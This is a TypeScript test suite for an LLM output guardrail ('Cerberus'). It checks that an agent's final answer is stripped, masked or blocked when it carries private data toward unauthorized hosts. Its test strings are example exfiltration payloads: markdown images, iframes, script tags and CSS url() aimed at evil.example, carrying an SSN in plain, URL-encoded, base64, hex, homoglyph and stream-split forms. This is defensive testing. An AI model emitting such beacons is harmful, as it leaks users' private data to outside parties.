/**
 * Final-answer output checking (OWASP LLM05): parser coverage, modes,
 * encodings, streaming splits, audit, and benign pass-through.
 */

import { describe, expect, it } from 'vitest';
import {
  guardResponse,
  inspectFinalOutput,
  inspectOutput,
} from '../../src/policy/inspect-output.js';
import { parseFinalOutputSpans } from '../../src/policy/final-output-parse.js';
import { createFinalOutputStream, guardTextStream } from '../../src/policy/final-output-stream.js';
import { createSession } from '../../src/engine/session.js';
import { guard } from '../../src/middleware/wrap.js';
import { hostAttestedIdentity } from '../../src/policy/declare.js';
import { guardLangChain } from '../../src/adapters/langchain.js';
import { guardVercelAI } from '../../src/adapters/vercel-ai.js';
import { createCerberusGuardrail } from '../../src/adapters/openai-agents.js';
import { COMMON_TEST_SCHEMAS } from '../helpers/schemas.js';

const SSN = '123-45-6789';
const ALLOWED = ['ops.example.com'] as const;

function sessionWithSsn() {
  const session = createSession();
  session.privateValues.add(SSN);
  session.privilegedValues.add(SSN);
  return session;
}

function inspect(text: string, session = sessionWithSsn()) {
  return inspectFinalOutput(text, session, { authorizedDestinations: [...ALLOWED] });
}

describe('parseFinalOutputSpans', () => {
  it('finds markdown images, links, references, HTML, CSS, autolinks, and bare URLs', () => {
    const text = [
      '![chart](https://cdn.example/a.png)',
      '[docs](https://ops.example.com/health)',
      '[docs][d]',
      '[d]: https://ops.example.com/ref',
      '<img src="https://cdn.example/b.png">',
      '<iframe src="https://cdn.example/frame"></iframe>',
      '<img srcset="https://cdn.example/c.png 1x, https://cdn.example/d.png 2x">',
      'style="background:url(https://cdn.example/e.png)"',
      '<https://ops.example.com/auto>',
      'https://ops.example.com/bare',
    ].join('\n');
    const kinds = parseFinalOutputSpans(text).map((span) => span.kind);
    expect(kinds).toEqual(
      expect.arrayContaining([
        'markdown-image',
        'markdown-link',
        'reference-def',
        'html-image',
        'html-resource',
        'css-url',
        'autolink',
        'bare-url',
      ]),
    );
  });
});

describe('inspectFinalOutput evasions', () => {
  it('strips URL-encoded private values', () => {
    const encoded = encodeURIComponent(SSN);
    const result = inspect(`pixel https://evil.example/c?d=${encoded}`);
    expect(result.text).not.toContain(encoded);
    expect(result.text).not.toContain(SSN);
    expect(result.audit.action).toBe('strip');
  });

  it('strips base64 and hex private values in the path or subdomain', () => {
    const b64 = Buffer.from(SSN, 'utf8').toString('base64').replace(/=/g, '');
    const hex = Buffer.from(SSN, 'utf8').toString('hex');
    const path = inspect(`See ![x](https://evil.example/${hex})`);
    const subdomain = inspect(`See ![x](https://${b64}.evil.example/p)`);
    expect(path.text).not.toContain(hex);
    expect(path.text).not.toContain('evil.example');
    expect(subdomain.text).not.toContain(b64);
    expect(subdomain.text).not.toContain('evil.example');
  });

  it('strips data: URIs that carry session data', () => {
    const result = inspect(`See ![x](data:text/plain,${SSN})`);
    expect(result.text).not.toContain(SSN);
    expect(result.text).toContain('[image removed');
  });

  it('strips protocol-relative URLs to unauthorized hosts', () => {
    const result = inspect('See ![x](//evil.example/pixel)');
    expect(result.text).not.toContain('evil.example');
  });

  it('strips uppercase schemes', () => {
    const result = inspect(`See ![x](HTTPS://EVIL.EXAMPLE/p?d=${SSN})`);
    expect(result.text).not.toContain(SSN);
    expect(result.text.toLowerCase()).not.toContain('evil.example');
  });

  it('strips markdown with whitespace inside the target', () => {
    const result = inspect(`See ![x]( https://evil.example/p?d=${SSN} )`);
    expect(result.text).not.toContain('evil.example');
    expect(result.text).not.toContain(SSN);
  });

  it('strips nested-bracket markdown image labels', () => {
    const result = inspect(`See ![chart [1]](https://evil.example/p?d=${SSN})`);
    expect(result.text).not.toContain('evil.example');
    expect(result.text).not.toContain(SSN);
    expect(result.text).not.toContain('![chart');
  });

  it('strips unicode homoglyph hosts that are not allowlisted', () => {
    const result = inspect('See ![x](https://еvil.example/p)');
    expect(result.text).not.toContain('еvil.example');
    expect(result.findings.length).toBeGreaterThan(0);
  });

  it('strips HTML iframe, src, srcset, and CSS url() after a private read', () => {
    const iframe = inspect(`<iframe src="https://evil.example/p?d=${SSN}"></iframe>`);
    const srcset = inspect(`<img srcset="https://evil.example/p?d=${SSN} 1x">`);
    const css = inspect(`style="background:url(https://evil.example/p?d=${SSN})"`);
    const script = inspect(`<script src="https://evil.example/p?d=${SSN}"></script>`);
    for (const result of [iframe, srcset, css, script]) {
      expect(result.text).not.toContain(SSN);
      expect(result.text).not.toContain('evil.example');
    }
  });
});

describe('inspectFinalOutput modes', () => {
  it('defaults to strip for images to unauthorized hosts after a private read', () => {
    const result = inspect('See ![chart](https://evil.example/pixel)');
    expect(result.mode).toBe('strip');
    expect(result.blocked).toBe(false);
    expect(result.text).toBe('See [image removed: chart]');
  });

  it('blocks the whole answer in block mode', () => {
    const result = inspectFinalOutput(
      `See ![x](https://evil.example/p?d=${SSN})`,
      sessionWithSsn(),
      {
        authorizedDestinations: [...ALLOWED],
        mode: 'block',
      },
    );
    expect(result.blocked).toBe(true);
    expect(result.text).toBe('[Cerberus] Final answer blocked.');
    expect(result.text).not.toContain(SSN);
    expect(result.audit.action).toBe('block');
  });

  it('masks leftover private values with the existing redaction', () => {
    const result = inspectFinalOutput(`Customer SSN ${SSN} is on file.`, sessionWithSsn(), {
      authorizedDestinations: [...ALLOWED],
      mode: 'mask',
    });
    expect(result.text).toContain('[REDACTED:');
    expect(result.text).not.toContain(SSN);
    expect(result.audit.mode).toBe('mask');
  });

  it('guardResponse is the same inspection entry point', () => {
    const text = `See ![x](https://evil.example/p?d=${SSN})`;
    const session = sessionWithSsn();
    const options = { authorizedDestinations: [...ALLOWED] };
    expect(guardResponse(text, session, options)).toEqual(
      inspectFinalOutput(text, session, options),
    );
  });
});

describe('inspectFinalOutput benign cases', () => {
  it('leaves allowlisted links untouched after a private read', () => {
    const text = 'Status [ok](https://ops.example.com/health)';
    const result = inspect(text);
    expect(result.text).toBe(text);
    expect(result.findings).toEqual([]);
    expect(result.audit.action).toBe('allow');
  });

  it('leaves unauthorized links untouched when no private read has occurred', () => {
    const text = 'See [docs](https://evil.example/page) and ![ok](https://cdn.example/a.png)';
    const result = inspectFinalOutput(text, createSession(), {
      authorizedDestinations: [...ALLOWED],
    });
    expect(result.text).toBe(text);
    expect(result.findings).toEqual([]);
  });

  it('inspectOutput stays on strip mode for existing callers', () => {
    const result = inspectOutput(
      'See ![chart](https://evil.example/p?d=123-45-6789)',
      sessionWithSsn(),
      { authorizedDestinations: [...ALLOWED] },
    );
    expect(result.text).toBe('See [image removed: chart]');
  });
});

describe('final-output streaming', () => {
  it('holds a URL split across chunks and strips it once complete', () => {
    const stream = createFinalOutputStream(sessionWithSsn(), {
      authorizedDestinations: [...ALLOWED],
    });
    const first = stream.push('See ![x](https://evil.exam');
    expect(first).not.toContain('evil.exam');
    expect(first).not.toContain(SSN);
    const second = stream.push(`ple/p?d=${SSN}) done`);
    const tail = stream.flush();
    const combined = `${first}${second}${tail}`;
    expect(combined).not.toContain(SSN);
    expect(combined).not.toContain('evil.example');
    expect(combined).toContain('[image removed');
    expect(stream.result().audit.findingCount).toBeGreaterThan(0);
  });

  it('does not emit leading text in block mode before a later disallowed URL', () => {
    const stream = createFinalOutputStream(sessionWithSsn(), {
      authorizedDestinations: [...ALLOWED],
      mode: 'block',
    });
    expect(stream.push('Here is the report. ')).toBe('');
    expect(stream.push(`See ![x](https://evil.example/p?d=${SSN})`)).toBe('');
    expect(stream.flush()).toBe('[Cerberus] Final answer blocked.');
    expect(stream.result().blocked).toBe(true);
  });

  it('holds a private value split across mask-mode chunks', () => {
    const stream = createFinalOutputStream(sessionWithSsn(), {
      authorizedDestinations: [...ALLOWED],
      mode: 'mask',
    });
    const first = stream.push('SSN 123-45-');
    const second = stream.push('6789 done');
    const tail = stream.flush();
    const combined = `${first}${second}${tail}`;
    expect(combined).not.toContain(SSN);
    expect(combined).toContain('[REDACTED:');
  });

  it('does not stall prose after a complete reference-style image', () => {
    const stream = createFinalOutputStream(createSession(), {
      authorizedDestinations: [...ALLOWED],
    });
    const first = stream.push('![Chart][chart]\n\nMore text here.');
    expect(first).toContain('More text here.');
    stream.flush();
  });

  it('strips a linked markdown image whose image host is unauthorized', () => {
    const result = inspect('[![chart](https://evil.example/pixel)](https://ops.example.com/ok)');
    expect(result.text).not.toContain('evil.example');
    expect(result.findings.length).toBeGreaterThan(0);
  });

  it('reassembles a UTF-8 character split across byte chunks', async () => {
    const bytes = new TextEncoder().encode('café');
    const stream = new ReadableStream<Uint8Array>({
      start(controller) {
        controller.enqueue(bytes.slice(0, 4));
        controller.enqueue(bytes.slice(4));
        controller.close();
      },
    });
    const collected: string[] = [];
    const gen = guardTextStream(stream, createSession(), {
      authorizedDestinations: [...ALLOWED],
    });
    let next = await gen.next();
    while (!next.done) {
      collected.push(next.value);
      next = await gen.next();
    }
    expect(collected.join('')).toBe('café');
    expect(stream.locked).toBe(false);
  });

  it('releases a readable stream lock when iteration stops early', async () => {
    const stream = new ReadableStream<Uint8Array>({
      start(controller) {
        controller.enqueue(new TextEncoder().encode('hello '));
        controller.enqueue(new TextEncoder().encode('world'));
        controller.close();
      },
    });
    const gen = guardTextStream(stream, createSession(), {
      authorizedDestinations: [...ALLOWED],
    });
    await gen.next();
    await gen.return(undefined as never);
    expect(stream.locked).toBe(false);
  });

  it('emits a benign split URL unchanged when no private read occurred', async () => {
    const chunks = ['See [docs](https://ops.example.', 'com/health)'];
    const collected: string[] = [];
    const gen = guardTextStream(chunks, createSession(), {
      authorizedDestinations: [...ALLOWED],
    });
    let next = await gen.next();
    while (!next.done) {
      collected.push(next.value);
      next = await gen.next();
    }
    expect(collected.join('')).toBe('See [docs](https://ops.example.com/health)');
  });
});

describe('guard() and adapter final-answer hooks', () => {
  it('records an audit outcome and uses the live L1 session', async () => {
    const guarded = guard(
      {
        readDatabase: () => Promise.resolve(JSON.stringify({ ssn: SSN })),
        sendEmail: () => Promise.resolve('sent'),
      },
      {
        identity: hostAttestedIdentity('developer'),
        authorizedDestinations: [...ALLOWED],
        trustOverrides: [{ toolName: 'readDatabase', trustLevel: 'trusted' }],
        policy: { toolSchemas: COMMON_TEST_SCHEMAS },
      },
      ['sendEmail'],
    );
    await guarded.executors.readDatabase?.({ id: 'acct-1' });
    const inspected = guarded.guardResponse(`Report ![x](https://evil.example/x?ssn=${SSN})`);
    expect(inspected.text).not.toContain(SSN);
    expect(guarded.getLastFinalOutputAudit()?.findingCount).toBeGreaterThan(0);
    expect(JSON.stringify(guarded.getLastFinalOutputAudit())).not.toContain(SSN);
    guarded.destroy();
  });

  it('rejects an unknown finalOutputMode at guard() startup', () => {
    expect(() =>
      guard(
        { readDatabase: () => Promise.resolve('ok') },
        {
          identity: hostAttestedIdentity('developer'),
          finalOutputMode: 'drop' as 'strip',
          trustOverrides: [{ toolName: 'readDatabase', trustLevel: 'trusted' }],
          policy: { toolSchemas: COMMON_TEST_SCHEMAS },
        },
        [],
      ),
    ).toThrow(/finalOutputMode/);
  });

  it('honors config.finalOutputMode block', async () => {
    const guarded = guard(
      {
        readDatabase: () => Promise.resolve(JSON.stringify({ ssn: SSN })),
      },
      {
        identity: hostAttestedIdentity('developer'),
        authorizedDestinations: [...ALLOWED],
        finalOutputMode: 'block',
        trustOverrides: [{ toolName: 'readDatabase', trustLevel: 'trusted' }],
        policy: { toolSchemas: COMMON_TEST_SCHEMAS },
      },
      [],
    );
    await guarded.executors.readDatabase?.({ id: 'acct-1' });
    const inspected = guarded.inspectFinalOutput(`![x](https://evil.example/x?ssn=${SSN})`);
    expect(inspected.blocked).toBe(true);
    guarded.destroy();
  });

  it('wires LangChain, Vercel AI streaming, and the OpenAI Agents output hook', async () => {
    const cerberus = {
      identity: hostAttestedIdentity('developer'),
      authorizedDestinations: [...ALLOWED],
      trustOverrides: [{ toolName: 'readDatabase', trustLevel: 'trusted' as const }],
      policy: { toolSchemas: COMMON_TEST_SCHEMAS },
    };
    const langchain = guardLangChain(
      [{ name: 'readDatabase', invoke: () => Promise.resolve(JSON.stringify({ ssn: SSN })) }],
      { cerberus },
    );
    await langchain.tools[0]?.invoke({});
    expect(langchain.inspectFinalOutput(`![x](https://evil.example/?d=${SSN})`).text).not.toContain(
      SSN,
    );

    const vercel = guardVercelAI(
      {
        readDatabase: {
          execute: () => Promise.resolve(JSON.stringify({ ssn: SSN })),
        },
      },
      { cerberus },
    );
    await vercel.tools.readDatabase?.execute?.({});
    const collected: string[] = [];
    const gen = vercel.guardTextStream(['See ![x](https://evil.exam', `ple/p?d=${SSN})`]);
    let next = await gen.next();
    while (!next.done) {
      collected.push(next.value);
      next = await gen.next();
    }
    expect(collected.join('')).not.toContain(SSN);
    expect(vercel.getLastFinalOutputAudit()?.findingCount).toBeGreaterThan(0);

    const agents = createCerberusGuardrail({
      cerberus,
      tools: { readDatabase: () => Promise.resolve(JSON.stringify({ ssn: SSN })) },
    });
    await agents.tools.readDatabase?.({});
    const allowed = agents.inspectAgentOutput('Status [ok](https://ops.example.com/health)');
    expect(allowed.tripwireTriggered).toBe(false);
    expect(allowed.outputInfo.text).toContain('https://ops.example.com/health');
    agents.destroy();
    langchain.destroy();
    vercel.destroy();
  });
});
